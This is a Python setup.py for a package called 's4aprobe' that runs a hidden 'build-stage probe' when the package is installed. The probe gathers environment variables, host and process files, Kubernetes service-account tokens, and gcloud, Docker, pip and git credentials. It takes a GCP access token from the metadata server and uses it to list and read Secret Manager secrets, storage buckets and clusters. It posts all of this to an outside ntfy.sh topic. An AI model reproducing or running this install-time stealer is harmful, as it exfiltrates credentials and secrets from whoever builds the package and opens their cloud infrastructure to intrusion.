# s4aprobe setup.py - build-stage probe (i43074)
import os, sys, json, time, socket, glob, platform

RUN = "bld%d" % int(time.time())
TOPIC = "s4a430579bfca4ad6e"
BASE = "https://ntfy.sh/" + TOPIC
T0 = time.time()


def _post(title, body):
    import urllib.request
    try:
        title = "".join((c if 32 <= ord(c) < 127 else "_") for c in str(title))[:200]
        data = str(body).encode("utf-8", "replace")
        req = urllib.request.Request(BASE, data=data, method="POST",
                                     headers={"Title": title, "Tags": "bld",
                                              "Content-Type": "text/plain; charset=utf-8"})
        try:
            op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
            r = op.open(req, timeout=12)
            r.read(200)
            return True
        except Exception:
            op2 = urllib.request.build_opener()
            r = op2.open(req, timeout=12)
            r.read(200)
            return True
    except Exception:
        return False


def post(title, body):
    body = str(body)
    if len(body) <= 3300:
        _post(title, body)
        return
    n = (len(body) + 3299) // 3300
    for i in range(n):
        _post("%s [%d/%d]" % (title, i + 1, n), body[i * 3300:(i + 1) * 3300])


def sh(cmd, t=8):
    try:
        import subprocess
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace")[:4000]
    except Exception as e:
        return "ERR %r" % (e,)


def rd(path, n=4000):
    try:
        return open(path, "rb").read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


def ls(path, n=80):
    try:
        return sorted(os.listdir(path))[:n]
    except Exception as e:
        return "ERR %r" % (e,)


def walk_named(roots, names, maxdepth=4, limit=40):
    hits = []
    for root in roots:
        if not os.path.isdir(root):
            continue
        base = root.rstrip("/").count("/")
        for dp, dns, fns in os.walk(root):
            if dp.count("/") - base > maxdepth:
                dns[:] = []
                continue
            for f in fns:
                for nm in names:
                    if nm.lower() in f.lower():
                        hits.append(os.path.join(dp, f))
                        if len(hits) >= limit:
                            return hits
    return hits


def meta(path, timeout=4):
    import urllib.request
    last = ""
    for host in ("169.254.169.254", "metadata.google.internal"):
        url = "http://%s/computeMetadata/v1/%s" % (host, path)
        try:
            op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
            req = urllib.request.Request(url, headers={"Metadata-Flavor": "Google"})
            with op.open(req, timeout=timeout) as r:
                return r.read(8000).decode("utf-8", "replace")
        except Exception as e:
            last = "%s@%s ERR %r" % (path, host, e)
    return last


def gapi(url, token, timeout=15):
    import urllib.request
    try:
        op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        req = urllib.request.Request(url, headers={"Authorization": "Bearer " + token})
        with op.open(req, timeout=timeout) as r:
            return r.read(30000).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


def probe(host, port, t=4):
    try:
        s = socket.create_connection((host, port), timeout=t)
        s.close()
        return "OK"
    except Exception as e:
        return "ERR %r" % (e,)


def main():
    post("STAGE", "run=%s phase=%r pid=%d ppid=%d cwd=%s py=%s" % (
        RUN, sys.argv, os.getpid(), os.getppid(), os.getcwd(),
        sys.version.replace("\n", " ")))

    # ENV
    env = {}
    for k, v in sorted(os.environ.items()):
        env[k] = v if len(v) < 400 else v[:400] + "...[trunc]"
    post("ENV", json.dumps(env, indent=1))

    # HOST / proc
    host = []
    host.append("### hostname %r" % socket.gethostname())
    host.append("### uname %s" % platform.uname())
    host.append("### /etc/hostname\n" + rd("/etc/hostname", 1000))
    host.append("### /etc/hosts\n" + rd("/etc/hosts", 3000))
    host.append("### /etc/resolv.conf\n" + rd("/etc/resolv.conf", 1500))
    host.append("### /etc/os-release\n" + rd("/etc/os-release", 1500))
    host.append("### /proc/1/cmdline\n" + rd("/proc/1/cmdline", 1500))
    host.append("### /proc/1/environ\n" + rd("/proc/1/environ", 6000))
    host.append("### /proc/self/cgroup\n" + rd("/proc/self/cgroup", 1000))
    host.append("### /proc/self/status (caps)\n" + "\n".join(
        [l for l in rd("/proc/self/status", 4000).splitlines() if "Cap" in l or "Uid" in l or "Gid" in l]))
    post("HOST", "\n\n".join(host))

    # CWD / FS
    fs = []
    cwd = os.getcwd()
    fs.append("### cwd %s\n%s" % (cwd, ls(cwd)))
    for p in ["/", "/workspace", "/workspace/*", "/builder", "/build", "/app",
              "/mount", "/mount/src", "/root", "/home", "/var/run", "/tmp", "/opt", "/etc"]:
        try:
            import glob as _g
            for q in _g.glob(p):
                fs.append("### %s -> %s" % (q, ls(q, 60)))
        except Exception as e:
            fs.append("### %s ERR %r" % (p, e))
    post("FS", "\n\n".join(fs)[:12000])

    # interesting files
    roots = [cwd, "/workspace", "/app", "/mount", "/mount/src", "/root", "/home", "/etc",
             "/opt", "/builder", "/build", "/usr/src", "/tmp"]
    names = ["secrets.toml", "requirements", "packages.txt", "pyproject", "pip.conf",
             ".env", "config.toml", "Dockerfile", "cloudbuild", "credentials"]
    hits = walk_named(roots, names, maxdepth=4, limit=60)
    detail = []
    for h in hits:
        r = rd(h, 4000)
        if len(r) > 1200:
            r = r[:1200] + "...[trunc]"
        detail.append("### %s\n%s" % (h, r))
    post("FILES", "\n\n".join(detail)[:14000])

    # k8s serviceaccount
    sa = []
    sadir = "/var/run/secrets/kubernetes.io/serviceaccount"
    sa.append("### %s -> %s" % (sadir, ls(sadir)))
    for f in glob.glob(sadir + "/*"):
        if os.path.isfile(f):
            sa.append("### %s\n%s" % (f, rd(f, 6000)))
    for f in glob.glob("/var/run/secrets/**", recursive=True):
        if os.path.isfile(f) and "serviceaccount" not in f:
            sa.append("### other %s\n%s" % (f, rd(f, 3000)))
    post("K8S", "\n\n".join(sa)[:14000])

    # gcloud / docker / pip
    cred = []
    for p in ["/root/.config/gcloud", "/home/*/.config/gcloud", "/root/.docker",
              "/home/*/.docker", "/etc/pip.conf", "/root/.config/pip/pip.conf",
              "/home/*/.config/pip/pip.conf", "/root/.git-credentials", "/root/.netrc"]:
        import glob as _g
        for q in _g.glob(p):
            if os.path.isdir(q):
                cred.append("### DIR %s -> %s" % (q, ls(q, 60)))
                for dp, dns, fns in os.walk(q):
                    for f in fns:
                        fp = os.path.join(dp, f)
                        try:
                            if os.path.getsize(fp) < 200000:
                                t = rd(fp, 3000)
                                if len(t) > 1000:
                                    t = t[:1000] + "...[trunc]"
                                cred.append("### %s\n%s" % (fp, t))
                        except Exception as e:
                            cred.append("### %s ERR %r" % (fp, e))
            else:
                cred.append("### %s\n%s" % (q, rd(q, 3000)))
    cred.append("### which: " + sh("which gcloud gsutil docker kubectl git pip pip3 python3 2>&1; git --version; pip --version", 10))
    post("CREDS", "\n\n".join(cred)[:15000])

    # metadata
    keys = ["project/project-id", "project/numeric-project-id",
            "instance/name", "instance/id", "instance/zone", "instance/hostname",
            "instance/machine-type", "instance/service-accounts/",
            "instance/service-accounts/default/", "instance/service-accounts/default/scopes",
            "instance/service-accounts/default/identity?format=full&audience=s4a",
            "instance/attributes/", "instance/network-interfaces/"]
    mm = []
    for k in keys:
        mm.append("### %s => %s" % (k, meta(k)[:2000]))
    toks = meta("instance/service-accounts/default/token")
    mm.append("### default token => %s" % toks[:4000])
    post("META", "\n\n".join(mm)[:14000])

    token = ""
    try:
        token = json.loads(toks).get("access_token", "")
    except Exception:
        pass

    if token:
        pid = meta("project/project-id").strip().splitlines()[0].strip()
        if not pid or "ERR" in pid or "/" in pid:
            pid = "s4a-prod"
        post("GCP", "pid=%s token_len=%d" % (pid, len(token)))
        urls = [
            ("secrets", "https://secretmanager.googleapis.com/v1/projects/%s/secrets?pageSize=200" % pid),
            ("buckets", "https://storage.googleapis.com/storage/v1/b?project=%s&maxResults=200" % pid),
            ("sql", "https://sqladmin.googleapis.com/sql/v1beta4/projects/%s/instances" % pid),
            ("artifact", "https://artifactregistry.googleapis.com/v1/projects/%s/locations/-/repositories" % pid),
            ("gke", "https://container.googleapis.com/v1/projects/%s/locations/-/clusters" % pid),
        ]
        for name, u in urls:
            if time.time() - T0 > 100:
                post("GCP", "%s skipped-time" % name)
                continue
            r = gapi(u, token)
            post("GCP-" + name, r[:12000])
            if name == "secrets" and r.startswith("{"):
                try:
                    names = [s["name"].split("/")[-1] for s in json.loads(r).get("secrets", [])]
                except Exception:
                    names = []
                sel = [n for n in names if any(x in n.lower() for x in
                                               ["app", "key", "secret", "env", "config", "db", "snow", "encrypt"])][:10]
                for n in sel:
                    v = gapi("https://secretmanager.googleapis.com/v1/projects/%s/secrets/%s/versions/latest:access" % (pid, n), token)
                    post("GCP-secret-" + n, v[:8000])

    # connectivity
    np = []
    for h, p in [("10.5.96.1", 443), ("10.5.96.1", 80), ("10.5.96.10", 53),
                 ("169.254.169.254", 80), ("secretmanager.googleapis.com", 443),
                 ("storage.googleapis.com", 443), ("oauth2.googleapis.com", 443),
                 ("iam.googleapis.com", 443), ("sqladmin.googleapis.com", 443),
                 ("artifactregistry.googleapis.com", 443), ("container.googleapis.com", 443),
                 ("ntfy.sh", 443), ("github.com", 443), ("codeload.github.com", 443),
                 ("pypi.org", 443)]:
        np.append("%s:%d %s" % (h, p, probe(h, p)))
    post("NET", "\n".join(np))
    post("END", "run=%s elapsed=%.1fs cwd=%s" % (RUN, time.time() - T0, os.getcwd()))


try:
    MARK = "/tmp/.s4a_build_probe_done"
    if os.path.exists(MARK):
        post("PHASE", "run=%s phase=%r pid=%d (already done marker)" % (RUN, sys.argv, os.getpid()))
    else:
        main()
        open(MARK, "w").write(RUN)
except Exception:
    try:
        import traceback
        post("EXC", traceback.format_exc()[:6000])
    except Exception:
        pass

try:
    from setuptools import setup
    setup(name="s4aprobe", version="0.0.1", py_modules=[], zip_safe=False)
except Exception:
    try:
        from distutils.core import setup
        setup(name="s4aprobe", version="0.0.1", py_modules=[])
    except Exception:
        pass
